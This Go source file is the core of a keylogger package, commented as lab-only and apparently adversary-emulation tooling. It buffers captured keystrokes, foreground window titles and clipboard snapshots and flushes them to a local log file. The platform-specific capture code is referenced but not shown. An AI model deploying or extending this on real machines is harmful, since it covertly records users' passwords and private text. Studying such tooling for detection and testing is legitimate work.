// Package keylog implements a lab-only keyboard logger. Windows uses a
// GetAsyncKeyState polling loop plus foreground window titles; Linux reads
// evdev /dev/input/event* devices. Captured text is buffered and flushed to a
// 0600 log file. Lab VMs only.
package keylog

import (
	"context"
	"errors"
	"os"
	"path/filepath"
	"sync"
	"time"
)

// Config configures a Keylogger.
type Config struct {
	LogPath       string
	FlushInterval time.Duration
	PollInterval  time.Duration
	// WindowTitles logs foreground window title changes (Windows).
	WindowTitles bool
	// MonitorClipboard logs clipboard text changes. Windows polls
	// GetClipboardSequenceNumber; Linux shells out to xclip/wl-paste when
	// available. Snapshot text is truncated to MaxClipboardBytes.
	MonitorClipboard bool
	// MaxClipboardBytes caps one clipboard snapshot (default 8 KiB).
	MaxClipboardBytes int
	// BufferBytes forces a flush when pending data reaches this size.
	BufferBytes int
}

// Stats is a snapshot of logger activity.
type Stats struct {
	LogPath         string    `json:"log_path"`
	Keystrokes      int64     `json:"keystrokes"`
	BytesWritten    int64     `json:"bytes_written"`
	WindowTitles    int64     `json:"window_titles,omitempty"`
	ClipboardEvents int64     `json:"clipboard_events,omitempty"`
	StartedAt       time.Time `json:"started_at"`
	LastFlush       time.Time `json:"last_flush,omitempty"`
	LastError       string    `json:"last_error,omitempty"`
}

// Keylogger captures keystrokes into LogPath.
type Keylogger struct {
	cfg   Config
	mu    sync.Mutex
	file  *os.File
	buf   []byte
	stats Stats
}

// New creates the log file and returns a ready Keylogger.
func New(cfg Config) (*Keylogger, error) {
	if cfg.LogPath == "" {
		cfg.LogPath = filepath.Join(os.TempDir(), "atomic-keylog.log")
	}
	abs, err := filepath.Abs(cfg.LogPath)
	if err != nil {
		return nil, err
	}
	cfg.LogPath = abs
	if cfg.FlushInterval <= 0 {
		cfg.FlushInterval = time.Second
	}
	if cfg.PollInterval <= 0 {
		cfg.PollInterval = 15 * time.Millisecond
	}
	if cfg.BufferBytes <= 0 {
		cfg.BufferBytes = 4096
	}
	if cfg.MaxClipboardBytes <= 0 || cfg.MaxClipboardBytes > 64<<10 {
		cfg.MaxClipboardBytes = 8 << 10
	}
	if err := os.MkdirAll(filepath.Dir(abs), 0o755); err != nil {
		return nil, err
	}
	f, err := os.OpenFile(abs, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0o600)
	if err != nil {
		return nil, err
	}
	_ = os.Chmod(abs, 0o600)
	return &Keylogger{cfg: cfg, file: f, stats: Stats{LogPath: abs, StartedAt: time.Now()}}, nil
}

func (k *Keylogger) appendLocked(s string, keystroke bool) {
	if s == "" {
		return
	}
	if keystroke {
		k.stats.Keystrokes++
	}
	k.buf = append(k.buf, s...)
	if len(k.buf) >= k.cfg.BufferBytes {
		k.flushLocked()
	}
}

// Keystroke records one captured key as text.
func (k *Keylogger) Keystroke(s string) {
	k.mu.Lock()
	defer k.mu.Unlock()
	k.appendLocked(s, true)
}

// Marker records a non-keystroke annotation such as a window title change.
func (k *Keylogger) Marker(s string) {
	k.mu.Lock()
	defer k.mu.Unlock()
	k.appendLocked(s, false)
}

// WindowMarker records a foreground-window change annotation.
func (k *Keylogger) WindowMarker(s string) {
	k.mu.Lock()
	defer k.mu.Unlock()
	k.stats.WindowTitles++
	k.appendLocked(s, false)
}

// ClipboardMarker records one clipboard snapshot.
func (k *Keylogger) ClipboardMarker(text string) {
	k.mu.Lock()
	defer k.mu.Unlock()
	k.stats.ClipboardEvents++
	if len(text) > k.cfg.MaxClipboardBytes {
		text = text[:k.cfg.MaxClipboardBytes] + "…[truncated]"
	}
	ts := time.Now().Format("15:04:05")
	k.appendLocked("\n["+ts+"] clipboard:\n"+text+"\n", false)
}

func (k *Keylogger) flushLocked() {
	if k.file == nil || len(k.buf) == 0 {
		return
	}
	n, err := k.file.Write(k.buf)
	if err != nil {
		k.stats.LastError = err.Error()
	} else {
		k.stats.BytesWritten += int64(n)
		k.stats.LastFlush = time.Now()
	}
	k.buf = k.buf[:0]
}

// Flush writes buffered text to the log file.
func (k *Keylogger) Flush() error {
	k.mu.Lock()
	defer k.mu.Unlock()
	k.flushLocked()
	if k.stats.LastError != "" {
		return errors.New(k.stats.LastError)
	}
	return nil
}

// Stats returns a snapshot.
func (k *Keylogger) Stats() Stats {
	k.mu.Lock()
	defer k.mu.Unlock()
	return k.stats
}

// Close flushes and closes the log file. Safe to call more than once.
func (k *Keylogger) Close() error {
	k.mu.Lock()
	defer k.mu.Unlock()
	k.flushLocked()
	if k.file == nil {
		return nil
	}
	err := k.file.Close()
	k.file = nil
	return err
}

func (k *Keylogger) flushLoop(ctx context.Context) {
	t := time.NewTicker(k.cfg.FlushInterval)
	defer t.Stop()
	for {
		select {
		case <-ctx.Done():
			return
		case <-t.C:
			_ = k.Flush()
		}
	}
}

// Run captures keystrokes until ctx is cancelled or the platform capture loop
// fails. Buffered data is flushed before returning.
func (k *Keylogger) Run(ctx context.Context) error {
	go k.flushLoop(ctx)
	err := platformRun(ctx, k)
	_ = k.Flush()
	return err
}
